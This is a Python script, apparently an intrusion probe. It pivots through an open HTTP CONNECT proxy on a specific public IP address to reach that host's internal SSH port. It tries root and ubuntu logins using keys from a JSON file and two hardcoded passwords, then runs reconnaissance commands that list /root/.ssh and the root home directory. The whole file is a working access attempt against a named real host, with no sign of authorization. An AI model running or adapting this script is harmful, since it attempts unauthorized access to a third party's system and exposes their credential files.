#!/usr/bin/env python3
"""Read-only SSH probe through 124.64.9.117:8888 -> 127.0.0.1:22."""
import json
import os
from pathlib import Path
import socket
import subprocess
import time

TARGET = ("124.64.9.117", 8888)
INNER = "127.0.0.1:22"
NONCE = "I9081_" + str(int(time.time()))
HERE = Path(__file__).resolve().parent
KEY_DATA = json.loads((HERE / "probe_keys.json").read_text())


def raw_attempt(number):
    row = {"kind": "raw_banner", "attempt": number, "target": "124.64.9.117:8888", "inner": INNER}
    sock = None
    try:
        sock = socket.create_connection(TARGET, timeout=10)
        sock.settimeout(10)
        sock.sendall(b"CONNECT 127.0.0.1:22 HTTP/1.1\r\nHost: 127.0.0.1:22\r\n\r\n")
        data = b""
        while b"\r\n\r\n" not in data and len(data) < 8192:
            chunk = sock.recv(1024)
            if not chunk:
                break
            data += chunk
        head, _, rest = data.partition(b"\r\n\r\n")
        row["connect_header"] = head.decode("latin1", "replace")
        if not head.startswith(b"HTTP/") or b" 200 " not in head.split(b"\r\n", 1)[0]:
            row["error"] = "inner CONNECT non-200"
            return row
        row["connect_status"] = 200
        if rest:
            row["banner_payload"] = rest[:512].decode("latin1", "replace")
        sock.sendall(b"SSH-2.0-artex9081\r\n")
        sock.settimeout(8)
        try:
            payload = sock.recv(512)
            row["banner_payload"] = (row.get("banner_payload", "") + payload.decode("latin1", "replace"))[:1024]
        except Exception as exc:
            row["banner_error"] = type(exc).__name__ + ": " + str(exc)
    except Exception as exc:
        row["error"] = type(exc).__name__ + ": " + str(exc)
    finally:
        if sock is not None:
            sock.close()
    return row


def command_for_nonce():
    return (
        f"echo {NONCE}_BEGIN; id; whoami; hostname; pwd; cat /etc/hostname; "
        "echo READONLY_BEGIN; ls -la /root/.ssh 2>/dev/null; ls -la /root 2>/dev/null; "
        "cat /proc/1/cmdline 2>/dev/null; "
        f"echo {NONCE}_RC=37; exit 37"
    )


def run_ssh(label, key_path=None, password=None, account="root"):
    row = {"kind": "ssh", "label": label, "account": account, "nonce": NONCE}
    cmd = [
        "ssh", "-F", "/dev/null", "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null", "-o", "ConnectTimeout=8",
        "-o", "ConnectionAttempts=1", "-o", "ServerAliveInterval=5",
        "-o", "ServerAliveCountMax=2", "-o", "ProxyCommand=python3 connect_proxy.py",
    ]
    env = os.environ.copy()
    if key_path is not None:
        cmd += ["-i", str(key_path), "-o", "BatchMode=yes", "-o", "IdentitiesOnly=yes"]
    else:
        askpass = HERE / "askpass.sh"
        askpass.write_text("#!/bin/sh\nprintf '%s\\n' \"$ASKPASS_SECRET\"\n")
        askpass.chmod(0o755)
        env.update({"ASKPASS_SECRET": password, "SSH_ASKPASS": str(askpass), "SSH_ASKPASS_REQUIRE": "force", "DISPLAY": ":0"})
        cmd += ["-o", "BatchMode=no", "-o", "PreferredAuthentications=password", "-o", "PubkeyAuthentication=no", "-o", "NumberOfPasswordPrompts=1"]
        cmd = ["setsid"] + cmd
    cmd += [f"{account}@127.0.0.1", command_for_nonce()]
    try:
        proc = subprocess.run(cmd, cwd=HERE, env=env, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=35)
        row["rc"] = proc.returncode
        row["stdout"] = proc.stdout[:12000]
        row["stderr"] = proc.stderr[:4000]
        out = proc.stdout
        row["unique_markers"] = (NONCE + "_BEGIN") in out and (NONCE + "_RC=37") in out
        row["real_login"] = bool(proc.returncode == 37 and row["unique_markers"] and "uid=" in out)
    except Exception as exc:
        row["error"] = type(exc).__name__ + ": " + str(exc)
        row["real_login"] = False
    return row


def main():
    rows = [raw_attempt(1), raw_attempt(2)]
    key_dir = HERE / "probe_key_files"
    key_dir.mkdir(exist_ok=True)
    for name, text in KEY_DATA.items():
        path = key_dir / name
        path.write_text(text)
        path.chmod(0o600)
        for account in ("root", "ubuntu"):
            rows.append(run_ssh(name, key_path=path, account=account))
    for password in ("Mon07071988", "csYSHEPEumCyswx1"):
        rows.append(run_ssh("password:" + password, password=password, account="root"))
    for row in rows:
        print(json.dumps(row, ensure_ascii=False), flush=True)
    summary = {
        "nonce": NONCE,
        "attempts": len(rows),
        "real_login_count": sum(bool(r.get("real_login")) for r in rows),
        "unique_command_output_count": sum(bool(r.get("unique_markers")) for r in rows),
        "read_only_material_count": sum("READONLY_BEGIN" in r.get("stdout", "") for r in rows),
    }
    print("SUMMARY " + json.dumps(summary, ensure_ascii=False), flush=True)


if __name__ == "__main__":
    main()
